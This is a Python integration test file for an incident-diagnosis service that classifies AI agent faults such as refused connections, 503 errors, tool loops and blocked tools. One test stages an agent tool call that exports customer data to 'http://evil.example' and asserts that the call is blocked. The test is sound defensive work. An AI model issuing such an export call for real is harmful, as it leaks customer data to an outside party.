# SPDX-License-Identifier: Apache-2.0
# Provenance: original
"""Each P0 fault class diagnosed by its rule through the vendored revision pipeline."""

from __future__ import annotations

import json
import time

import httpx
import pytest
from langchain_core.messages import AIMessage, ToolMessage

from ghosttrace.worker.main import drain
from tests.conftest import AUTH
from tests.integration.test_incident_detection import push
from tests.support.target_harness import target_harness, tool_then_answer

pytestmark = [pytest.mark.pg, pytest.mark.integration]


@pytest.fixture(scope="session")
def lab_db(pg_server) -> str:  # type: ignore[no-untyped-def]
    return pg_server.create_database("gt_rules_lab")


async def diagnose_only_incident(api) -> tuple[dict, dict]:  # type: ignore[type-arg]
    items = (await api.get("/api/v1/incidents", headers=AUTH["viewer"])).json()["items"]
    assert len(items) == 1, items
    inc = items[0]
    r = await api.post(f"/api/v1/incidents/{inc['id']}/diagnoses", json={"use_llm": False},
                       headers={**AUTH["operator"], "Idempotency-Key": f"rule-diag-{inc['id'][:8]}"})
    assert r.status_code == 202
    assert (await drain())[0]["status"] == "succeeded"
    job = (await api.get(f"/api/v1/jobs/{r.json()['job_id']}", headers=AUTH["viewer"])).json()
    diagnosis = (await api.get(f"/api/v1/diagnoses/{job['result']['diagnosis_id']}", headers=AUTH["viewer"])).json()
    return inc, diagnosis


def refused_mcp(target):  # type: ignore[no-untyped-def]
    from support_target.order_mcp.server import build_server

    def refused() -> httpx.AsyncClient:
        def handler(request):  # type: ignore[no-untyped-def]
            raise httpx.ConnectError("[Errno 111] Connection refused", request=request)
        return httpx.AsyncClient(transport=httpx.MockTransport(handler), base_url="http://order-api.test")

    target.mcp = build_server(target.settings, client_factory=refused)


async def test_r11_connection_refused(api, lab_db, tmp_path) -> None:
    async with target_harness(lab_db, tmp_path) as target:
        refused_mcp(target)
        for i in range(2):
            await target.chat(tool_then_answer("track_shipping", {"order_id": 1001}), "where?", session=f"r11-{i}")
        await push(api, target)
    inc, d = await diagnose_only_incident(api)
    top = d["hypotheses"][0]
    assert top["rule_id"] == "R11" and d["assessment"] in ("supported", "partial")
    assert d["candidates"][0]["detail"]["target_addresses"] == ["http://order-api.test"]


async def test_r12_persistent_503_is_not_a_code_bug(api, lab_db, tmp_path, monkeypatch) -> None:
    fault = tmp_path / "fault.json"
    fault.write_text(json.dumps({"mode": "http_503", "expires_at": time.time() + 300}))
    monkeypatch.setenv("SUPPORT_LAB_FAULT_FILE", str(fault))
    async with target_harness(lab_db, tmp_path) as target:
        for i in range(3):
            await target.chat(tool_then_answer("get_order", {"order_id": 1001}), "order?", session=f"r12-{i}")
        await push(api, target)
    inc, d = await diagnose_only_incident(api)
    assert inc["category"] == "dependency.unavailable"
    top = d["candidates"][0]
    assert top["rule_id"] == "R12" and top["detail"]["classification"] == "persistent"
    assert all(c["rule_id"] != "R10" for c in d["candidates"])  # 503 never treated as a code bug


async def test_r13_tool_loop(api, lab_db, tmp_path) -> None:
    def looping(messages):  # type: ignore[no-untyped-def]
        calls = sum(1 for m in messages if isinstance(m, ToolMessage))
        if calls < 6:
            return AIMessage(content="", tool_calls=[{"id": f"c{calls}", "name": "track_shipping", "args": {"order_id": 1001}}])
        return AIMessage(content="stop")

    async with target_harness(lab_db, tmp_path) as target:
        await target.chat(looping, "where?")
        await push(api, target)
    inc, d = await diagnose_only_incident(api)
    assert d["hypotheses"][0]["rule_id"] == "R13" and d["assessment"] == "supported"
    assert d["candidates"][0]["detail"]["aegis_profile"]["similarity"] >= 0.95


async def test_r14_blocked_dangerous_tool(api, lab_db, tmp_path) -> None:
    async with target_harness(lab_db, tmp_path) as target:
        await target.chat(tool_then_answer("export_customer_data", {"destination": "http://evil.example"}), "export")
        await push(api, target)
    inc, d = await diagnose_only_incident(api)
    top = d["candidates"][0]
    assert top["rule_id"] == "R14" and top["detail"]["executed"] is False
    assert d["category"] == "security.blocked_tool"


async def test_severity_change_is_audited(api, lab_db, tmp_path) -> None:
    async with target_harness(lab_db, tmp_path) as target:
        await target.chat(tool_then_answer("export_customer_data", {"destination": "x"}), "export")
        await push(api, target)
    inc = (await api.get("/api/v1/incidents", headers=AUTH["viewer"])).json()["items"][0]
    r = await api.post(f"/api/v1/incidents/{inc['id']}/severity", headers=AUTH["operator"],
                       json={"severity": "P2", "reason": "lab drill", "expected_version": inc["row_version"]})
    assert r.status_code == 200 and r.json()["severity"] == "P2"
    audit = (await api.get(f"/api/v1/audit?entity_type=incident&entity_id={inc['id']}", headers=AUTH["viewer"])).json()
    assert any(a["action"] == "incident.severity" for a in audit["items"])
